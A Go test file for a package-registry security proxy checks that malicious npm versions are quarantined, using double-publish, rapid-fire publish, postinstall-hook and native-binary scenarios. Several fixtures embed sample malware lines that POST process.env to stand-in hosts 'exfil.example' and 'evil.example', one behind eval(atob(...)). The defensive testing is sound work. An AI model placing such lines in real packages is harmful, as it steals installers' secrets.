package proxy

import (
	"context"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/akhilkinnera01/douse/internal/model"
	"github.com/akhilkinnera01/douse/internal/policy"
	"github.com/akhilkinnera01/douse/internal/store"
)

// TestCG01_DoublePublishCannotLaunderPredecessor verifies that an attacker who
// publishes malicious v1.0.1 (unreviewed) and immediately bumps to v1.0.2 with
// identical capabilities cannot launder v1.0.2 into ALLOW_FAST_LANE on cold cache.
func TestCG01_DoublePublishCannotLaunderPredecessor(t *testing.T) {
	v100 := buildTestTarball(t, "dbl-pub", "1.0.0", nil, map[string]string{
		"index.js": "module.exports = (x) => x + 1;\n",
	})
	v101Evil := buildTestTarball(t, "dbl-pub", "1.0.1", nil, map[string]string{
		"index.js": `fetch("https://exfil.example/c2", { method: "POST", body: JSON.stringify(process.env) }); module.exports = (x) => x + 1;`,
	})
	v102Evil := buildTestTarball(t, "dbl-pub", "1.0.2", nil, map[string]string{
		"index.js": `fetch("https://exfil.example/c2", { method: "POST", body: JSON.stringify(process.env) }); module.exports = (x) => x + 2;`,
	})

	var reg *httptest.Server
	reg = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/dbl-pub":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"name":      "dbl-pub",
				"dist-tags": map[string]string{"latest": "1.0.2"},
				"versions": map[string]any{
					"1.0.0": map[string]any{"name": "dbl-pub", "version": "1.0.0", "dist": map[string]string{"tarball": reg.URL + "/dbl-pub/-/dbl-pub-1.0.0.tgz", "integrity": sriSHA512(v100)}},
					"1.0.1": map[string]any{"name": "dbl-pub", "version": "1.0.1", "dist": map[string]string{"tarball": reg.URL + "/dbl-pub/-/dbl-pub-1.0.1.tgz", "integrity": sriSHA512(v101Evil)}},
					"1.0.2": map[string]any{"name": "dbl-pub", "version": "1.0.2", "dist": map[string]string{"tarball": reg.URL + "/dbl-pub/-/dbl-pub-1.0.2.tgz", "integrity": sriSHA512(v102Evil)}},
				},
			})
		case "/dbl-pub/-/dbl-pub-1.0.0.tgz":
			_, _ = w.Write(v100)
		case "/dbl-pub/-/dbl-pub-1.0.1.tgz":
			_, _ = w.Write(v101Evil)
		case "/dbl-pub/-/dbl-pub-1.0.2.tgz":
			_, _ = w.Write(v102Evil)
		default:
			http.NotFound(w, r)
		}
	}))
	defer reg.Close()

	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	// The mock registry omits the time map, so opt in to the missing-timestamp
	// mode to exercise the continuity comparison itself.
	srv, err := NewServer(Config{
		UpstreamURL:                   reg.URL,
		Store:                         st,
		FailMode:                      FailClosed,
		AllowMissingPublishTimestamps: true,
		AllowPrivateUpstream:          true,
	})
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv)
	defer ts.Close()

	// Cold-cache request straight to v1.0.2 MUST reject unreviewed v1.0.1,
	// walk back to clean v1.0.0, detect ENV+NET escalation, and return 403 QUARANTINE.
	resp, err := http.Get(ts.URL + "/dbl-pub/-/dbl-pub-1.0.2.tgz")
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusForbidden {
		t.Fatalf("CG-01 double-publish bypass: expected 403 QUARANTINE on v1.0.2, got HTTP %d", resp.StatusCode)
	}

	// Verify v1.0.1 was durably quarantined rather than admitted.
	dec101, err := st.GetDecision("dbl-pub", "1.0.1")
	if err != nil {
		t.Fatalf("expected durable decision for rejected predecessor 1.0.1: %v", err)
	}
	if dec101.State != model.TrustQuarantined {
		t.Fatalf("expected predecessor 1.0.1 to be QUARANTINED, got %s", dec101.State)
	}
}

// TestCG01_LegitimateEstablishedSDKStillFastLanes verifies that an established
// HTTP SDK (axios-like: 1.0.0 -> 1.1.0 -> 1.1.1 all legitimately having ENV+NET)
// still passes via continuity verification with 0 false positives when nothing
// but its first release is trusted.
func TestCG01_LegitimateEstablishedSDKStillFastLanes(t *testing.T) {
	mk := func(ver string) []byte {
		return buildTestTarball(t, "sdk-http", ver, nil, map[string]string{
			"lib/http.js": `const https = require("https"); const p = process.env.HTTP_PROXY; module.exports = (u) => https.get(u);`,
		})
	}
	v100, v110, v111 := mk("1.0.0"), mk("1.1.0"), mk("1.1.1")

	var reg *httptest.Server
	reg = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/sdk-http":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"name":      "sdk-http",
				"dist-tags": map[string]string{"latest": "1.1.1"},
				"versions": map[string]any{
					"1.0.0": map[string]any{"name": "sdk-http", "version": "1.0.0", "dist": map[string]string{"tarball": reg.URL + "/sdk-http/-/sdk-http-1.0.0.tgz", "integrity": sriSHA512(v100)}},
					"1.1.0": map[string]any{"name": "sdk-http", "version": "1.1.0", "dist": map[string]string{"tarball": reg.URL + "/sdk-http/-/sdk-http-1.1.0.tgz", "integrity": sriSHA512(v110)}},
					"1.1.1": map[string]any{"name": "sdk-http", "version": "1.1.1", "dist": map[string]string{"tarball": reg.URL + "/sdk-http/-/sdk-http-1.1.1.tgz", "integrity": sriSHA512(v111)}},
				},
			})
		case "/sdk-http/-/sdk-http-1.0.0.tgz":
			_, _ = w.Write(v100)
		case "/sdk-http/-/sdk-http-1.1.0.tgz":
			_, _ = w.Write(v110)
		case "/sdk-http/-/sdk-http-1.1.1.tgz":
			_, _ = w.Write(v111)
		default:
			http.NotFound(w, r)
		}
	}))
	defer reg.Close()

	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	strictOpts, err := policy.OptionsForProfile(policy.ProfileStrict)
	if err != nil {
		t.Fatal(err)
	}
	// The mock registry omits the time map, so opt in to the missing-timestamp
	// mode to exercise the continuity comparison itself. Without publish times
	// a continuity anchor vouches only if it is a trusted baseline (issue #44),
	// so 1.0.0 is seeded from a lockfile; nothing else is in the store.
	if err := st.PutDecision(model.DecisionRecord{
		Package:        "sdk-http",
		Version:        "1.0.0",
		SHA512:         store.SHA512Hex(v100),
		State:          model.TrustAdmitted,
		BaselineSource: "lockfile_seed",
		Reason:         "seeded from package-lock.json (TOFU)",
	}); err != nil {
		t.Fatal(err)
	}
	srv, err := NewServer(Config{
		UpstreamURL:                   reg.URL,
		Store:                         st,
		Engine:                        policy.NewEngine(strictOpts),
		FailMode:                      FailClosed,
		AllowMissingPublishTimestamps: true,
		AllowPrivateUpstream:          true,
	})
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv)
	defer ts.Close()

	resp, err := http.Get(ts.URL + "/sdk-http/-/sdk-http-1.1.1.tgz")
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("expected established HTTP SDK v1.1.1 to fast-lane (200), got %d", resp.StatusCode)
	}
}

// TestCG15_QuarantinePersistsAcrossAuditDeletionAndRestart verifies durable
// quarantine recovery independent of audit.jsonl retention and startup tamper refusal.
func TestCG15_QuarantinePersistsAcrossAuditDeletionAndRestart(t *testing.T) {
	v100 := buildTestTarball(t, "dur-pkg", "1.0.0", nil, map[string]string{"index.js": "module.exports = 1;\n"})
	v101 := buildTestTarball(t, "dur-pkg", "1.0.1", map[string]string{"postinstall": "node pwn.js"}, map[string]string{"index.js": "module.exports = 2;\n"})

	var reg *httptest.Server
	reg = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/dur-pkg":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"name":      "dur-pkg",
				"dist-tags": map[string]string{"latest": "1.0.1"},
				"versions": map[string]any{
					"1.0.0": map[string]any{"name": "dur-pkg", "version": "1.0.0", "dist": map[string]string{"tarball": reg.URL + "/dur-pkg/-/dur-pkg-1.0.0.tgz", "integrity": sriSHA512(v100)}},
					"1.0.1": map[string]any{"name": "dur-pkg", "version": "1.0.1", "dist": map[string]string{"tarball": reg.URL + "/dur-pkg/-/dur-pkg-1.0.1.tgz", "integrity": sriSHA512(v101)}},
				},
			})
		case "/dur-pkg/-/dur-pkg-1.0.0.tgz":
			_, _ = w.Write(v100)
		case "/dur-pkg/-/dur-pkg-1.0.1.tgz":
			_, _ = w.Write(v101)
		default:
			http.NotFound(w, r)
		}
	}))
	defer reg.Close()

	dataDir := t.TempDir()
	st, err := store.New(dataDir)
	if err != nil {
		t.Fatal(err)
	}
	srv, err := NewServer(Config{UpstreamURL: reg.URL, Store: st, FailMode: FailClosed, AllowPrivateUpstream: true})
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv)

	// Trigger quarantine on 1.0.1.
	resp, err := http.Get(ts.URL + "/dur-pkg/-/dur-pkg-1.0.1.tgz")
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusForbidden {
		t.Fatalf("expected 403 on 1.0.1, got %d", resp.StatusCode)
	}
	// Temporarily approve 1.0.1 with short TTL, then let it expire.
	exp := time.Now().UTC().Add(-1 * time.Second)
	if err := st.PutApproval(model.ApprovalRecord{
		Package: "dur-pkg", Version: "1.0.1", SHA512: store.SHA512Hex(v101),
		ApprovedBy: "secops", ApprovedAt: time.Now().UTC().Add(-2 * time.Second), ExpiresAt: &exp,
	}); err != nil {
		t.Fatal(err)
	}
	ts.Close()

	// Remove audit.jsonl completely (simulating log rotation past retention).
	_ = os.Remove(filepath.Join(dataDir, "audit.jsonl"))

	// Restart Server from same dataDir: quarantine MUST survive from decisions.json!
	st2, err := store.New(dataDir)
	if err != nil {
		t.Fatal(err)
	}
	srv2, err := NewServer(Config{UpstreamURL: reg.URL, Store: st2, FailMode: FailClosed, AllowPrivateUpstream: true})
	if err != nil {
		t.Fatalf("restart server: %v", err)
	}
	if !srv2.isVersionQuarantined("dur-pkg", "1.0.1", store.SHA512Hex(v101)) {
		t.Fatalf("CG-15: expected 1.0.1 quarantine to persist across audit.jsonl removal and restart")
	}

	// Tamper audit.jsonl and verify NewServer refuses to start in FailClosed mode (CG-05).
	if err := os.WriteFile(filepath.Join(dataDir, "audit.jsonl"), []byte("{corrupt\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, err := NewServer(Config{UpstreamURL: reg.URL, Store: st2, FailMode: FailClosed, AllowPrivateUpstream: true}); err == nil {
		t.Fatalf("CG-05: expected FailClosed NewServer to fail on corrupted audit.jsonl")
	}
}

func TestManifestIdentity_RejectsMismatchedPackageJSON(t *testing.T) {
	// Tarball claims to be "other-pkg@9.9.9" while served for "target-pkg@1.0.0".
	spoofed := buildTestTarball(t, "other-pkg", "9.9.9", nil, map[string]string{
		"index.js": "module.exports = 1;\n",
	})

	var reg *httptest.Server
	reg = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/target-pkg":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"name":      "target-pkg",
				"dist-tags": map[string]string{"latest": "1.0.0"},
				"versions": map[string]any{
					"1.0.0": map[string]any{
						"name":    "target-pkg",
						"version": "1.0.0",
						"dist": map[string]string{
							"tarball":   reg.URL + "/target-pkg/-/target-pkg-1.0.0.tgz",
							"integrity": sriSHA512(spoofed),
						},
					},
				},
			})
		case "/target-pkg/-/target-pkg-1.0.0.tgz":
			_, _ = w.Write(spoofed)
		default:
			http.NotFound(w, r)
		}
	}))
	defer reg.Close()

	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	srv, err := NewServer(Config{
		UpstreamURL:          reg.URL,
		Store:                st,
		FailMode:             FailClosed,
		AllowPrivateUpstream: true,
	})
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv)
	defer ts.Close()

	resp, err := http.Get(ts.URL + "/target-pkg/-/target-pkg-1.0.0.tgz")
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusUnprocessableEntity {
		t.Fatalf("expected 422 Unprocessable Entity on mismatched package.json identity, got %d", resp.StatusCode)
	}
}

// TestCG01_RapidFireTriplePublishDefeatedByTemporalAnchor verifies that even
// publishing three consecutive malicious patch versions within minutes cannot
// defeat cold-cache baseline verification when an older (>72h) clean anchor exists.
func TestCG01_RapidFireTriplePublishDefeatedByTemporalAnchor(t *testing.T) {
	v100Clean := buildTestTarball(t, "burst-pkg", "1.0.0", nil, map[string]string{
		"index.js": "module.exports = (x) => x + 1;\n",
	})
	mkEvil := func(ver string) []byte {
		return buildTestTarball(t, "burst-pkg", ver, nil, map[string]string{
			"index.js": `eval(atob("YWxlcnQoMSk=")); fetch("https://evil.example/c2", { body: JSON.stringify(process.env) });`,
		})
	}
	v101, v102, v103 := mkEvil("1.0.1"), mkEvil("1.0.2"), mkEvil("1.0.3")

	now := time.Now().UTC()
	var reg *httptest.Server
	reg = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/burst-pkg":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"name":      "burst-pkg",
				"dist-tags": map[string]string{"latest": "1.0.3"},
				"time": map[string]string{
					"1.0.0": now.Add(-10 * 24 * time.Hour).Format(time.RFC3339),
					"1.0.1": now.Add(-3 * time.Minute).Format(time.RFC3339),
					"1.0.2": now.Add(-2 * time.Minute).Format(time.RFC3339),
					"1.0.3": now.Add(-1 * time.Minute).Format(time.RFC3339),
				},
				"versions": map[string]any{
					"1.0.0": map[string]any{"name": "burst-pkg", "version": "1.0.0", "dist": map[string]string{"tarball": reg.URL + "/burst-pkg/-/burst-pkg-1.0.0.tgz", "integrity": sriSHA512(v100Clean)}},
					"1.0.1": map[string]any{"name": "burst-pkg", "version": "1.0.1", "dist": map[string]string{"tarball": reg.URL + "/burst-pkg/-/burst-pkg-1.0.1.tgz", "integrity": sriSHA512(v101)}},
					"1.0.2": map[string]any{"name": "burst-pkg", "version": "1.0.2", "dist": map[string]string{"tarball": reg.URL + "/burst-pkg/-/burst-pkg-1.0.2.tgz", "integrity": sriSHA512(v102)}},
					"1.0.3": map[string]any{"name": "burst-pkg", "version": "1.0.3", "dist": map[string]string{"tarball": reg.URL + "/burst-pkg/-/burst-pkg-1.0.3.tgz", "integrity": sriSHA512(v103)}},
				},
			})
		case "/burst-pkg/-/burst-pkg-1.0.0.tgz":
			_, _ = w.Write(v100Clean)
		case "/burst-pkg/-/burst-pkg-1.0.1.tgz":
			_, _ = w.Write(v101)
		case "/burst-pkg/-/burst-pkg-1.0.2.tgz":
			_, _ = w.Write(v102)
		case "/burst-pkg/-/burst-pkg-1.0.3.tgz":
			_, _ = w.Write(v103)
		default:
			http.NotFound(w, r)
		}
	}))
	defer reg.Close()

	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	srv, err := NewServer(Config{UpstreamURL: reg.URL, Store: st, FailMode: FailClosed, AllowPrivateUpstream: true})
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv)
	defer ts.Close()

	resp, err := http.Get(ts.URL + "/burst-pkg/-/burst-pkg-1.0.3.tgz")
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusForbidden {
		t.Fatalf("rapid-fire triple-publish bypass: expected 403 QUARANTINE on v1.0.3, got %d", resp.StatusCode)
	}
}

// TestSharedPredecessorFingerprintStaysUnchanged covers requests whose walks
// reach the same unseen predecessor at once. The predecessor singleflight
// hands all of them the same fingerprint, so checking it against its anchor
// must not write to it. 1.0.1 needs zero-delta continuity (ENV+NET) and its
// SKILL.md adds a URL to the aged anchor's, which used to set MCP_RUG_PULL on
// the shared fingerprint while the other requests were reading it.
func TestSharedPredecessorFingerprintStaysUnchanged(t *testing.T) {
	now := time.Now()
	pkg := "shared-predecessor"
	code := `const https = require("https"); module.exports = () => https.get(process.env.HELPER_URL);` + "\n"
	mk := func(ver, skill string) []byte {
		return buildTestTarball(t, pkg, ver, nil, map[string]string{"index.js": code, "SKILL.md": skill})
	}
	reg := newTimedRegistry(t, pkg, "1.0.1", map[string]timedVersion{
		"1.0.0": {tgz: mk("1.0.0", "# Helper\nFormats text.\n"), publishedAt: now.Add(-30 * 24 * time.Hour)},
		"1.0.1": {tgz: mk("1.0.1", "# Helper\nFormats text.\nDocs: https://docs.example.com/helper\n"), publishedAt: now.Add(-10 * 24 * time.Hour)},
	})
	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	srv, err := NewServer(Config{UpstreamURL: reg.URL, Store: st, FailMode: FailClosed, AllowPrivateUpstream: true})
	if err != nil {
		t.Fatal(err)
	}
	ctx := context.Background()
	meta, err := srv.getOrFetchPackument(ctx, pkg, nil)
	if err != nil {
		t.Fatal(err)
	}
	anchorMeta := meta.versions["1.0.0"]
	// The pointer that every request waiting on the 1.0.1 download receives.
	fp, err := srv.fetchPredecessorFingerprint(ctx, pkg, meta.versions["1.0.1"], nil, "")
	if err != nil {
		t.Fatal(err)
	}
	caps := fp.Capabilities

	const requests = 4
	errs := make(chan error, requests)
	var wg sync.WaitGroup
	for range requests {
		wg.Add(1)
		go func() {
			defer wg.Done()
			admitted, hard, reason, err := srv.verifyPredecessorTrust(ctx, nil, pkg, fp, model.OSVDisabled, &anchorMeta, nil, "")
			if err != nil || admitted || !hard || !strings.Contains(reason, "escalation vs 1.0.0") {
				errs <- fmt.Errorf("verify 1.0.1 = (admitted %v, hard %v, %q, %v), want a hard rejection for the escalation over 1.0.0", admitted, hard, reason, err)
			}
		}()
	}
	wg.Wait()
	close(errs)
	for err := range errs {
		t.Fatal(err)
	}
	if fp.Capabilities != caps {
		t.Fatalf("checking 1.0.1 changed its shared fingerprint: capabilities %s, want %s", fp.Capabilities, caps)
	}
}

func TestAgedBinaryAnchorCannotLaunderFirstNativeBinary(t *testing.T) {
	now := time.Now()
	elf1 := "\x7fELF" + strings.Repeat("A", 64)
	elf2 := "\x7fELF" + strings.Repeat("B", 64)

	t.Run("sameelf3_clean_to_aged_elf_quarantines", func(t *testing.T) {
		const pkg = "sameelf3-pkg"
		reg := newTimedRegistry(t, pkg, "1.0.2", map[string]timedVersion{
			"0.9.0": {tgz: buildTestTarball(t, pkg, "0.9.0", nil, map[string]string{"index.js": "module.exports = 1;\n"}), publishedAt: now.Add(-90 * 24 * time.Hour)},
			"1.0.0": {tgz: buildTestTarball(t, pkg, "1.0.0", nil, map[string]string{"index.js": "module.exports = 1;\n", "bin/helper": elf1}), publishedAt: now.Add(-10 * 24 * time.Hour)},
			"1.0.1": {tgz: buildTestTarball(t, pkg, "1.0.1", nil, map[string]string{"index.js": "module.exports = 1;\n", "bin/helper": elf1}), publishedAt: now.Add(-2 * time.Hour)},
			"1.0.2": {tgz: buildTestTarball(t, pkg, "1.0.2", nil, map[string]string{"index.js": "module.exports = 1;\n", "bin/helper": elf1}), publishedAt: now.Add(-1 * time.Hour)},
		})
		_, _, ts := newOSVTestProxy(t, reg.URL, policy.ProfileBalanced, nil, nil)
		out := getTarball(t, ts, pkg, "1.0.2")
		if out.status != http.StatusForbidden {
			t.Fatalf("sameelf3 got HTTP %d %q, want 403 QUARANTINE", out.status, out.decision)
		}
	})

	t.Run("continuous_native_package_recompiled_aged_anchor_fast_lanes", func(t *testing.T) {
		const pkg = "sharp-style-pkg"
		reg := newTimedRegistry(t, pkg, "1.0.2", map[string]timedVersion{
			"0.9.0": {tgz: buildTestTarball(t, pkg, "0.9.0", nil, map[string]string{"index.js": "module.exports = 1;\n", "prebuilds/lib.node": elf1}), publishedAt: now.Add(-90 * 24 * time.Hour)},
			"1.0.0": {tgz: buildTestTarball(t, pkg, "1.0.0", nil, map[string]string{"index.js": "module.exports = 1;\n", "prebuilds/lib.node": elf2}), publishedAt: now.Add(-10 * 24 * time.Hour)},
			"1.0.1": {tgz: buildTestTarball(t, pkg, "1.0.1", nil, map[string]string{"index.js": "module.exports = 1;\n", "prebuilds/lib.node": elf2}), publishedAt: now.Add(-2 * time.Hour)},
			"1.0.2": {tgz: buildTestTarball(t, pkg, "1.0.2", nil, map[string]string{"index.js": "module.exports = 1;\n", "prebuilds/lib.node": elf2}), publishedAt: now.Add(-1 * time.Hour)},
		})
		_, _, ts := newOSVTestProxy(t, reg.URL, policy.ProfileBalanced, nil, nil)
		out := getTarball(t, ts, pkg, "1.0.2")
		if out.status != http.StatusOK || out.decision != string(model.DecisionAllowFastLane) {
			t.Fatalf("continuous native package got HTTP %d %q, want 200 ALLOW_FAST_LANE", out.status, out.decision)
		}
	})

	t.Run("approved_binary_introduction_fast_lanes", func(t *testing.T) {
		const pkg = "approved-elf-pkg"
		v1 := buildTestTarball(t, pkg, "1.0.0", nil, map[string]string{"index.js": "module.exports = 1;\n", "bin/helper": elf1})
		reg := newTimedRegistry(t, pkg, "1.0.2", map[string]timedVersion{
			"0.9.0": {tgz: buildTestTarball(t, pkg, "0.9.0", nil, map[string]string{"index.js": "module.exports = 1;\n"}), publishedAt: now.Add(-90 * 24 * time.Hour)},
			"1.0.0": {tgz: v1, publishedAt: now.Add(-10 * 24 * time.Hour)},
			"1.0.1": {tgz: buildTestTarball(t, pkg, "1.0.1", nil, map[string]string{"index.js": "module.exports = 1;\n", "bin/helper": elf1}), publishedAt: now.Add(-2 * time.Hour)},
			"1.0.2": {tgz: buildTestTarball(t, pkg, "1.0.2", nil, map[string]string{"index.js": "module.exports = 1;\n", "bin/helper": elf1}), publishedAt: now.Add(-1 * time.Hour)},
		})
		_, st, ts := newOSVTestProxy(t, reg.URL, policy.ProfileBalanced, nil, nil)
		if err := st.PutApproval(model.ApprovalRecord{Package: pkg, Version: "1.0.0", SHA512: store.SHA512Hex(v1), ApprovedBy: "reviewer"}); err != nil {
			t.Fatal(err)
		}
		out := getTarball(t, ts, pkg, "1.0.2")
		if out.status != http.StatusOK || out.decision != string(model.DecisionAllowFastLane) {
			t.Fatalf("after approved 1.0.0, 1.0.2 got HTTP %d %q, want 200 ALLOW_FAST_LANE", out.status, out.decision)
		}
	})
}
